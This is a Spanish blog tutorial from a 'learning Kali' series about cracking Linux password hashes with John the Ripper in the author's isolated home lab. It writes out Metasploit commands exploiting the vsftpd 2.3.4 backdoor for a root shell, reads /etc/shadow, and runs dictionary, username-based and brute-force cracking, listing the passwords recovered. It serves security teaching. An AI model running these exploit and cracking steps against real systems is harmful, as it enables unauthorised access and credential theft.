---
title: "Aprendiendo Kali: rompí 6 de 7 contraseñas en minutos (la de root aguantó)"
seo_title: "John the Ripper en Kali: rompí 6 de 7 contraseñas"
date: 2026-12-17T16:52:54+01:00
draft: false
description: "Ataco las claves de mi máquina víctima con John the Ripper: diccionario, nombre de usuario y fuerza bruta. Qué cayó en segundos y qué aguantó."
tags: ["linux", "seguridad"]
series: ["Aprendiendo Kali"]
hook: "6 de 7 contraseñas rotas en minutos. La de root no cayó, y daba igual."
cover:
  image: "/img/portadas/aprendiendo-kali-john.webp"
  alt: "Portada: Aprendiendo Kali, rompiendo contraseñas con John"
  hiddenInSingle: true
---

En la lección anterior entré como root en mi víctima y miré el fichero donde Linux guarda las claves. Las vi... pero cifradas. Hoy toca la pregunta obvia: **¿se pueden romper?**

Todo esto, como siempre, en mi laboratorio aislado y contra una máquina que es mía.

## Antes de nada: qué es lo que se guarda

Linux **no guarda las contraseñas**, guarda su *huella* (un *hash*). Piensa en una trituradora de papel:

```text
"perro123"  ──►  [trituradora]  ──►  a8f3c9e1...
```

- La misma contraseña da **siempre el mismo código**.
- Pero del código **no se puede volver** a la contraseña, igual que del papel triturado no recuperas el folio.

Cuando entras, el sistema tritura lo que has escrito y compara con el código guardado. Si coincide, pasas.

Entonces, ¿cómo se rompe? **No se deshace: se hace trampa.** Pruebas palabras una a una, las pasas por la misma trituradora y esperas a que un código coincida:

```text
"hola"     ──►  77b2...  ✗
"123456"   ──►  5d41...  ✗
"batman"   ──►  c0de...  ✓   ¡esa es la contraseña!
```

Eso es lo que hace **John the Ripper** (`john`), y lo hace a cientos de miles de intentos por segundo. Imagínate a Flash probando llaves en una cerradura: así, pero sin salir corriendo de la habitación.

## Volver a entrar y llevarme las claves

Primero, un tropiezo: la víctima había perdido su IP al apagarse (se la puse a mano el otro día, y a mano se pierde). Y al ponérsela de nuevo, escribí `eth0` dos veces y me contestó `Host name lookup failure`. Un fallo de copiar, nada más.

Con el laboratorio otra vez en pie, repito la entrada de la lección anterior. Esta vez Metasploit ya no traía el mismo *payload* por defecto (el programa que se cuela en la víctima; este descarga otro con `curl`, y mi víctima es de 2008). Me quedo con el objetivo más simple, una consola directa:

```bash
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.10.10.20
set LHOST 10.10.10.10
set TARGET 1
run
```

Qué es cada `set`:

- **`RHOSTS`**: la víctima, a quién ataco (*Remote Host*).
- **`LHOST`**: Kali, desde donde ataco (*Local Host*). Con el payload anterior hacía falta, porque la víctima llamaba de vuelta a Kali. Con esta consola directa es Kali quien se conecta (al puerto 6200), así que aquí ya no pinta nada. No estorba, y lo dejo por costumbre.
- **`TARGET 1`**: el modo de ataque. El `1` es *Backdoor Command Shell*: entra por la puerta trasera y me da una terminal directa, sin descargar nada.

```text
[+] Backdoor has been spawned!
[*] Command shell session 1 opened (10.10.10.10:40701 -> 10.10.10.20:6200)
whoami
root
```

Root otra vez, sin contraseña. Ahora toca llevarme las claves. Todas viven en `/etc/shadow`, y yo solo quiero las líneas que tienen un hash de verdad:

```bash
grep '\$1\$' /etc/shadow
```

- `grep` filtra: enseña solo las líneas que contienen cierto texto.
- `\$1\$` es ese texto. Los hashes de este sistema empiezan por `$1$`, que significa **MD5-crypt**. Las barras `\` son para que la terminal lea los `$` como texto normal y no como variables.
- `/etc/shadow` es el fichero donde buscar.

Un detalle sobre ese `$1$`: es un método **viejo y flojo, que hoy ya no se usa**. Las distros actuales usan `yescrypt` (empieza por `$y$`): es el de serie en [Debian 11 o superior, Ubuntu 22.04 o superior, Fedora 35 o superior y la propia Kali](https://documentation.ubuntu.com/security/docs/security-features/cryptography/password-hashing). Mi víctima es de 2008 y se nota.

De unas 40 cuentas, **7 tienen contraseña**: `root`, `sys`, `klog`, `msfadmin`, `postgres`, `user` y `service`. ¿Y las demás? Son cuentas del sistema (`www-data`, `daemon`, `mail`...) que existen para que los programas funcionen, no para que entre una persona. En el campo de la contraseña no tienen un hash sino un `*` o un `!`, algo que ninguna contraseña del mundo puede producir al triturarse. No hay nada que romper. Copio las 7 a un fichero en Kali y a trabajar.

## Ataque 1: el diccionario

Un diccionario es una lista de contraseñas reales que la gente ha usado. El clásico es `rockyou`, con **14,3 millones** de palabras filtradas de una web en 2009 (viene en Kali). Hoy hay listas mucho más grandes: *RockYou2021* y *RockYou2024* son [recopilaciones de miles de millones de contraseñas de filtraciones](https://www.malwarebytes.com/blog/news/2024/07/rockyou2024-nearly-10-billion-passwords-leaked-online) (casi 10.000 millones la última). Para aprender, el de 14 millones sobra.

```bash
john --format=md5crypt --wordlist=/home/kali/rockyou.txt shadow.txt
```

- `john`: el programa.
- `--format=md5crypt`: qué "trituradora" se usó (la `$1$`). Si no, john tiene que adivinarlo.
- `--wordlist=...`: el diccionario, o sea, las palabras que va a probar.
- `shadow.txt`: mi fichero con las 7 claves.

En **2 minutos y 50 segundos** cayeron tres:

| Usuario | Contraseña |
|---|---|
| klog | `123456789` |
| sys | `batman` |
| service | `service` |

Esa última es de campeonato: el usuario `service` con la contraseña `service`. Es como esconder la llave de casa debajo del felpudo y, por si acaso, pegarle un cartel que ponga "llave".

## Ataque 2: usar el nombre de usuario como pista

Aquí viene lo que más me sorprendió. El modo `--single` no usa diccionario: coge el nombre de cada usuario y prueba variantes. Para `msfadmin` serían cosas como `msfadmin`, `Msfadmin`, `MSFADMIN`, `msfadmin1`, `msfadmin123` o `nimdafsm` (al revés).

```bash
john --single --format=md5crypt shadow.txt
```

- `--single`: en vez de un diccionario, usa la propia línea (el nombre de usuario) como fuente de ideas.

```text
user             (user)
postgres         (postgres)
msfadmin         (msfadmin)
```

**Menos de un segundo, tres claves más.** Eran el nombre de usuario tal cual. Con el diccionario no habían salido: esas palabras no estaban en la lista. Ya van **6 de 7**.

## Ataque 3: fuerza bruta (y el muro)

Solo quedaba `root`. Pruebo la fuerza bruta de verdad, que no usa lista sino combinaciones: empieza por las más cortas y probables (`a`, `b`... `aa`, `ab`...) y va subiendo.

```bash
john --incremental --max-run-time=120 --format=md5crypt shadow.txt
```

- `--incremental`: el modo de fuerza bruta de john.
- `--max-run-time=120`: que pare a los 120 segundos. Sin esto podría estar días.

Dos minutos, **41 millones de intentos**. Ni tan mal, para dos minutos. Y nada.

Pruebo otra cosa: una lista corta de contraseñas típicas de sistemas Unix, que trae Metasploit, con *reglas*. Las reglas hacen que cada palabra se pruebe también con mayúscula, con números al final, con `a` cambiada por `@`...

```bash
john --wordlist=/usr/share/wordlists/metasploit/unix_passwords.txt --rules --format=md5crypt shadow.txt
```

Ocho segundos y nada. Entonces cojo el diccionario grande, `rockyou`, y le pongo las mismas reglas (el mismo comando con `rockyou.txt` en vez de la lista corta). Mira lo que marca:

```text
0g 0:00:02:59 0.20% (ETA: 2026-12-18 16:51)
```

**0,20 % en 3 minutos y una estimación de 24 horas.** Son unos 29.000 millones de variantes a unos 330.000 por segundo.

¿Es mucho o poco? Para una CPU, es normal: MD5-crypt es lento a propósito (repite el cálculo mil veces para que probar cada palabra cueste). Mi máquina virtual tiene 4 núcleos y ahí está el límite real, más que en la propia virtualización. Una tarjeta gráfica hace este trabajo mucho más rápido (no la he podido usar aquí, así que no te doy números). Lo paro.

## Diccionario no es fuerza bruta

Casi todo lo que he hecho hoy ha sido **diccionario**, y no es lo mismo que la fuerza bruta pura:

- **Diccionario:** solo encuentra lo que ya está en la lista. Rápido.
- **Fuerza bruta:** encuentra cualquiera, pero con una contraseña larga tarda siglos.

Por eso `batman` cae en segundos y una clave larga y aleatoria, de las que genera un gestor como Vaultwarden, no está en ningún diccionario y la fuerza bruta no llega.

## Y root daba igual

Eso sí: que `root` aguantara no prueba que su clave sea fuerte. Solo que no cae con mi portátil en un tiempo razonable.

Y aquí viene la parte que más me hizo pensar: **nunca necesité romperla**. La puerta trasera del servidor FTP ya me dejaba entrar como root sin contraseña. De nada sirve una clave blindada si hay una puerta abierta al lado. Actualizar el software importa tanto como elegir bien las claves.

## Lo que viene

Todavía quedan muchas puertas abiertas en esta víctima, empezando por el telnet y el *bindshell* del puerto 1524.
